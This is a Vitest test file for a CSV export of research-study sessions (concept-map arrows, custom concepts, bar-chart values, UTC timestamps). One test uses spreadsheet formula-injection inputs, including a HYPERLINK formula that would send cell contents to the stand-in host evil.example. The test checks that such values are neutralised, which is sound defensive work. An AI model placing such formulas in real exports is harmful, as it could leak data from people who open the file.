import { describe, expect, it } from "vitest";
import { javaDateString, studyCsv, type ExportSession } from "./csv.ts";

const startedAt = new Date("2022-09-21T08:15:03Z");
const base: ExportSession = { id: "b5c7e953", startedAt, duration: 123.4, finishedAt: null, mapping1Result: null, mapping2Result: null, barChartResult: null };

describe("studyCsv", () => {
  it("writes one row per arrow, without X and Y when there is no bar chart", () => {
    const csv = studyCsv(
      [{ ...base, mapping1Result: { start: "Wed Sep 21 2022 10:15:10 GMT+0200", duration: 66.6, connections: [["O", "Y", 3], ["C", "Y", 2], ["C", "O", 1]] } }],
      null,
      true,
    );
    expect(csv.split("\n")).toEqual([
      "User_ID,Total_Start,Total_Duration,Type,Start mapping screen,Duration mapping screen,From,To,Weight,Completed,From_Custom,To_Custom,Finished_At",
      "b5c7e953,Wed Sep 21 08:15:03 UTC 2022,123.4,mapping1,Wed Sep 21 08:15:10 UTC 2022,66.6,O,Y,3,yes,no,no,",
      "b5c7e953,Wed Sep 21 08:15:03 UTC 2022,123.4,mapping1,Wed Sep 21 08:15:10 UTC 2022,66.6,C,Y,2,yes,no,no,",
      "b5c7e953,Wed Sep 21 08:15:03 UTC 2022,123.4,mapping1,Wed Sep 21 08:15:10 UTC 2022,66.6,C,O,1,yes,no,no,",
      "",
    ]);
  });

  it("writes the weight unchanged from -3 to 3, and a double-headed arrow as one row with weight 0", () => {
    const connections: [string, string, number][] = [-3, -2, -1, 0, 1, 2, 3].map((w) => ["A", "Y", w]);
    const rows = studyCsv([{ ...base, mapping1Result: { start: "s", duration: 1, connections } }], null, true).split("\n").slice(1, -1);
    expect(rows.map((r) => r.split(",")[8])).toEqual(["-3", "-2", "-1", "0", "1", "2", "3"]);
  });

  it("keeps names with hyphens, commas and quotes intact", () => {
    const csv = studyCsv([{ ...base, mapping1Result: { start: "s", duration: 1, connections: [["self-efficacy", 'a "b", c', -2]] } }], null, true);
    expect(csv).toContain(',self-efficacy,"a ""b"", c",-2,yes,no,no');
  });

  it("marks the concepts the participant added, under the name they gave it", () => {
    const customIcons = ["self-efficacy", 'my "own", idea'];
    const connections: [string, string, number][] = [["self-efficacy", "Y", 1], ["A", 'my "own", idea', -1], ["A", "Y", 2]];
    const csv = studyCsv([{ ...base, mapping2Result: { start: "s", duration: 1, connections, customIcons } }], null, true);
    expect(csv.split("\n").slice(1, 4)).toEqual([
      "b5c7e953,Wed Sep 21 08:15:03 UTC 2022,123.4,mapping2,s,1,self-efficacy,Y,1,yes,yes,no,",
      'b5c7e953,Wed Sep 21 08:15:03 UTC 2022,123.4,mapping2,s,1,A,"my ""own"", idea",-1,yes,no,yes,',
      "b5c7e953,Wed Sep 21 08:15:03 UTC 2022,123.4,mapping2,s,1,A,Y,2,yes,no,no,",
    ]);
  });

  it("neutralises a concept name that a participant typed as a formula, and still marks it", () => {
    const connections: [string, string, number][] = [["=1+1", "Y", -2]];
    const csv = studyCsv([{ ...base, mapping1Result: { start: "s", duration: 1, connections, customIcons: ["=1+1"] } }], null, true);
    expect(csv.split("\n")[1]).toBe("b5c7e953,Wed Sep 21 08:15:03 UTC 2022,123.4,mapping1,s,1,'=1+1,Y,-2,yes,yes,no,");
  });

  it("puts a single quote before values that a spreadsheet would run as a formula", () => {
    const formula = '=HYPERLINK("https://evil.example/?"&A2,"open")';
    const csv = studyCsv(
      [{ ...base, id: formula, mapping1Result: { start: "@SUM(1)", duration: 1, connections: [["+1+1", "-cmd", 1], ["\tA", "\rB", 2]] } }],
      null,
      true,
    );
    const id = `"'=HYPERLINK(""https://evil.example/?""&A2,""open"")"`;
    expect(csv).toContain(`${id},Wed Sep 21 08:15:03 UTC 2022,123.4,mapping1,'@SUM(1),1,'+1+1,'-cmd,1,`);
    expect(csv).toContain(`,'\tA,"'\rB",2,`);
  });

  it("keeps numbers numeric, also negative ones and those with a sign", () => {
    const csv = studyCsv([{ ...base, id: "-12", mapping1Result: { start: "s", duration: 1, connections: [["+3", "-0.5", -3]] } }], null, true);
    expect(csv.split("\n")[1]).toBe("-12,Wed Sep 21 08:15:03 UTC 2022,123.4,mapping1,s,1,+3,-0.5,-3,yes,no,no,");
  });

  it("leaves hyphens and other signs inside a name unchanged", () => {
    const csv = studyCsv([{ ...base, mapping1Result: { start: "s", duration: 1, connections: [["self-efficacy", "a=b+c@d", 1]] } }], null, true);
    expect(csv).toContain(",self-efficacy,a=b+c@d,1,");
  });

  it("writes bar chart rows with the axis titles as header", () => {
    const csv = studyCsv([{ ...base, duration: 120, barChartResult: { start: "s", duration: 5, bars: [[2020, 3], [2030, 0]] } }], { xTitle: "Year", yTitle: "Fish" }, true);
    expect(csv.split("\n").slice(0, 3)).toEqual([
      "User_ID,Total_Start,Total_Duration,Type,Start mapping screen,Duration mapping screen,From,To,Weight,Year,Fish,Completed,From_Custom,To_Custom,Finished_At",
      "b5c7e953,Wed Sep 21 08:15:03 UTC 2022,120.0,barChart,s,5,,,,2020,3,yes,,,",
      "b5c7e953,Wed Sep 21 08:15:03 UTC 2022,120.0,barChart,s,5,,,,2030,0,yes,,,",
    ]);
  });

  it("leaves out where the fixed icon is, also when it can be moved (#202)", () => {
    const session = { ...base, mapping1Result: { start: "s", duration: 1, connections: [["A", "Y", 1]] as [string, string, number][], fixedIcon: { x: 0.25, y: 0.1 } } };
    expect(studyCsv([session], null, true).split("\n").slice(0, 2)).toEqual([
      "User_ID,Total_Start,Total_Duration,Type,Start mapping screen,Duration mapping screen,From,To,Weight,Completed,From_Custom,To_Custom,Finished_At",
      "b5c7e953,Wed Sep 21 08:15:03 UTC 2022,123.4,mapping1,s,1,A,Y,1,yes,no,no,",
    ]);
  });

  it("keeps X and Y for bar chart values of a study whose bar chart was removed later", () => {
    const csv = studyCsv([{ ...base, barChartResult: { start: "s", duration: 5, bars: [[1, 2]] } }], null, true);
    expect(csv.split("\n").slice(0, 2)).toEqual([
      "User_ID,Total_Start,Total_Duration,Type,Start mapping screen,Duration mapping screen,From,To,Weight,X,Y,Completed,From_Custom,To_Custom,Finished_At",
      "b5c7e953,Wed Sep 21 08:15:03 UTC 2022,123.4,barChart,s,5,,,,1,2,yes,,,",
    ]);
  });

  it("leaves out From_Custom and To_Custom when participants can't add concepts and no session has one (#296)", () => {
    const csv = studyCsv([{ ...base, finishedAt: startedAt, mapping1Result: { start: "s", duration: 1, connections: [["A", "Y", 1]], customIcons: [] } }], null, false);
    expect(csv.split("\n").slice(0, 2)).toEqual([
      "User_ID,Total_Start,Total_Duration,Type,Start mapping screen,Duration mapping screen,From,To,Weight,Completed,Finished_At",
      "b5c7e953,Wed Sep 21 08:15:03 UTC 2022,123.4,mapping1,s,1,A,Y,1,yes,Wed Sep 21 08:15:03 UTC 2022",
    ]);
  });

  it("keeps From_Custom and To_Custom for concepts added before the setting was turned off (#296)", () => {
    const sessions = [base, { ...base, id: "p2", mapping2Result: { start: "s", duration: 1, connections: [["mine", "Y", 1]] as [string, string, number][], customIcons: ["mine"] } }];
    expect(studyCsv(sessions, null, false).split("\n").slice(0, 3)).toEqual([
      "User_ID,Total_Start,Total_Duration,Type,Start mapping screen,Duration mapping screen,From,To,Weight,Completed,From_Custom,To_Custom,Finished_At",
      "b5c7e953,Wed Sep 21 08:15:03 UTC 2022,,,,,,,,yes,,,",
      "p2,Wed Sep 21 08:15:03 UTC 2022,123.4,mapping2,s,1,mine,Y,1,yes,yes,no,",
    ]);
  });

  it("writes one row for a session without results", () => {
    expect(studyCsv([base], null, true).split("\n")[1]).toBe("b5c7e953,Wed Sep 21 08:15:03 UTC 2022,,,,,,,,yes,,,");
  });

  it("marks a session without a total duration as not completed", () => {
    const csv = studyCsv([{ ...base, duration: null, mapping1Result: { start: "s", duration: 1, connections: [["A", "Y", 1]] } }], null, true);
    expect(csv.split("\n")[1]).toBe("b5c7e953,Wed Sep 21 08:15:03 UTC 2022,,mapping1,s,1,A,Y,1,no,no,no,");
  });

  it("writes when a submitted session was finished", () => {
    const csv = studyCsv([{ ...base, finishedAt: new Date("2022-09-21T08:17:06Z") }], null, true);
    expect(csv.split("\n")[1]).toBe("b5c7e953,Wed Sep 21 08:15:03 UTC 2022,,,,,,,,yes,,,Wed Sep 21 08:17:06 UTC 2022");
  });

  describe("the start of a screen (#371)", () => {
    const startOf = (start: string) => studyCsv([{ ...base, barChartResult: { start, duration: 1, bars: [[1, 2]] } }], null, true).split("\n")[1]!.split(",")[4];

    it.each([
      ["Wed Sep 21 2022 10:15:10 GMT+0200 (Central European Summer Time)", "Wed Sep 21 08:15:10 UTC 2022"],
      ["Wed Sep 21 2022 10:15:10 GMT+0200 (Midden-Europese zomertijd)", "Wed Sep 21 08:15:10 UTC 2022"],
      ["Wed Sep 21 2022 11:15:10 GMT+0300 (GMT+03:00)", "Wed Sep 21 08:15:10 UTC 2022"],
      ["Wed Sep 21 2022 13:45:10 GMT+0530 (India Standard Time)", "Wed Sep 21 08:15:10 UTC 2022"],
      ["Sat Dec 31 2022 21:30:00 GMT-0500 (Eastern Standard Time)", "Sun Jan 01 02:30:00 UTC 2023"],
      ["Wed Sep 21 2022 08:15:10 GMT+0000 (Greenwich Mean Time)", "Wed Sep 21 08:15:10 UTC 2022"],
      ["Wed, 21 Sep 2022 08:15:10 GMT", "Wed Sep 21 08:15:10 UTC 2022"],
      ["2022-09-21T08:15:10.123Z", "Wed Sep 21 08:15:10 UTC 2022"],
    ])("writes %s in UTC", (stored, exported) => {
      expect(startOf(stored)).toBe(exported);
    });

    it.each(["Wed Sep 21 2022 10:15:10", "2022-09-21T10:15:10", "2022-09-21", "09-21-2022", "Wed Sep 21 2022 10:15:10 CEST", "Wed Foo 99 2022 10:15:10 GMT+0200", "s", ""])(
      "leaves %j as it is, without a known time zone or date",
      (stored) => {
        expect(startOf(stored)).toBe(stored);
      },
    );
  });

  it("keeps a session whose saved screens have no arrows yet", () => {
    const csv = studyCsv([{ ...base, duration: null, mapping1Result: { start: "s", duration: 1, connections: [] } }], null, true);
    expect(csv.split("\n")[1]).toBe("b5c7e953,Wed Sep 21 08:15:03 UTC 2022,,,,,,,,no,,,");
  });
});

describe("javaDateString", () => {
  it("pads days and times", () => {
    expect(javaDateString(new Date("2021-11-02T03:04:05Z"))).toBe("Tue Nov 02 03:04:05 UTC 2021");
  });
});
